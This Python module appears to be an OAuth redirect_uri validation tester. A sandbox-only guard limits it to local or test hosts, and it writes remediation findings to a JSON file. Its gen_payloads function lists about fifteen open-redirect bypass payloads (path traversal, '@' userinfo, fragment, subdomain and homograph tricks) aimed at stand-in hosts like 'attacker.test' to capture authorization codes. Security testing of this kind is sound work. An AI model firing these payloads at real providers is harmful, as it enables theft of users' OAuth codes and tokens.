"""
oauth_redirect_validator_logic — OAuth redirect_uri validation flaws (logic).
"""

from __future__ import annotations

import json
import os
import sys
import time
from datetime import UTC, datetime
from pathlib import Path
from typing import Any
from urllib.parse import quote, urlparse

try:
    import requests
except ImportError:
    print("[!] requests required", file=sys.stderr)
    sys.exit(1)

HARDRAIL_ENV = "OAUTH_PROVIDER_URL"
HARDRAIL_PREFIXES: tuple[str, ...] = (
    "http://localhost:",
    "http://127.0.0.1:",
    "http://192.168.",
    "http://10.",
    "http://172.",
    "https://test-",
    "https://sandbox-",
    "https://localhost:",
)


def hardrail_check() -> None:
    prefix = os.environ.get(HARDRAIL_ENV, "")
    if not any(prefix.startswith(p) for p in HARDRAIL_PREFIXES):
        sys.exit(f"[!] ABORT: {HARDRAIL_ENV} must start with sandbox prefix")


def gen_payloads(base_redirect: str, attacker_origin: str = "http://attacker.test") -> list[str]:
    parsed = urlparse(base_redirect)
    legitimate_host = parsed.netloc
    attacker_host = urlparse(attacker_origin).netloc
    return [
        f"{base_redirect}?next={attacker_origin}",
        f"{base_redirect}/redirect?url={attacker_origin}",
        f"{base_redirect}/../../../{attacker_host}",
        f"{base_redirect}/..%2F..%2F..%2F{attacker_host}",
        f"http://evil.{legitimate_host}",
        f"http://{legitimate_host}.{attacker_host}",
        f"{base_redirect}#@{attacker_host}",
        f"{base_redirect}#{attacker_origin}",
        f"http://{legitimate_host.replace('a', 'а')}",  # noqa: RUF001 - intentional homograph test
        f"http://{attacker_host}\\@{legitimate_host}",
        f"http://{legitimate_host}:80@{attacker_host}",
        f"http://{attacker_host}%2F{legitimate_host}",
        f"http://{legitimate_host}@{attacker_host}",
        f"http://127.0.0.1@{attacker_host}",
        f"http://[::1]@{attacker_host}",
    ]


class OAuthRedirectValidator:
    def __init__(self, client_id: str, base_redirect: str, output_dir: Path | None = None) -> None:
        from core.config import tmp_dir
        if output_dir is None:
            output_dir = tmp_dir() / "oauth-redirect"
        hardrail_check()
        self.provider = os.environ[HARDRAIL_ENV].rstrip("/")
        self.client_id = client_id
        self.base_redirect = base_redirect
        self.output_dir = output_dir
        self.output_dir.mkdir(parents=True, exist_ok=True)
        self.findings: dict[str, Any] = {
            "provider": self.provider,
            "client_id": client_id,
            "payloads_tested": 0,
            "successful_bypasses": [],
            "rejected_payloads": [],
            "ambiguous_responses": [],
            "remediation": "",
            "timestamp_utc": datetime.now(UTC).isoformat().replace("+00:00", "Z"),
        }

    def test_payload(self, redirect_uri: str) -> dict[str, Any] | None:
        time.sleep(2)
        url = f"{self.provider}/authorize?response_type=code&client_id={self.client_id}&redirect_uri={quote(redirect_uri, safe='')}&scope=openid&state=test"
        try:
            r = requests.get(url, allow_redirects=False, timeout=10)
        except requests.RequestException as e:
            print(f"[!] {redirect_uri}: {e}")
            return None
        loc = r.headers.get("Location", "")
        body_lower = (r.text or "").lower()
        result: dict[str, Any] = {
            "payload": redirect_uri,
            "status_code": r.status_code,
            "location_header": loc[:200] if loc else None,
            "verdict": "unknown",
        }
        if r.status_code == 302 and ("code=" in loc or "access_token=" in loc) and (any(host in loc for host in ["attacker", "evil"]) or "@" in loc):
            result["verdict"] = "BYPASS_SUCCESS"
            self.findings["successful_bypasses"].append(result)
            print(f"[+] BYPASS: {redirect_uri[:80]} → {loc[:120]}")
            return result
        if r.status_code in (400, 403) or "invalid" in body_lower or "redirect_uri" in body_lower:
            result["verdict"] = "REJECTED"
            self.findings["rejected_payloads"].append(result)
        else:
            result["verdict"] = "AMBIGUOUS"
            self.findings["ambiguous_responses"].append(result)
        return result

    def run(self) -> dict[str, Any]:
        print(f"[*] oauth-redirect-validator T1556 provider={self.provider} client_id={self.client_id}")
        payloads = gen_payloads(self.base_redirect)
        for p in payloads:
            self.test_payload(p)
            self.findings["payloads_tested"] += 1
        if self.findings["successful_bypasses"]:
            self.findings["remediation"] = (
                "CRITICAL: implement exact-match redirect_uri validation (no wildcards, "
                "no path traversal, no userinfo @). Reject ANY mismatch from registered URI. "
                "PKCE mandatory + state validated server-side."
            )
        else:
            self.findings["remediation"] = "OK — provider rejected all known bypass payloads."
        path = self.output_dir / "findings.json"
        with open(path, "w") as f:
            json.dump(self.findings, f, indent=2)
        print(f"[+] Findings: {path}")
        return self.findings
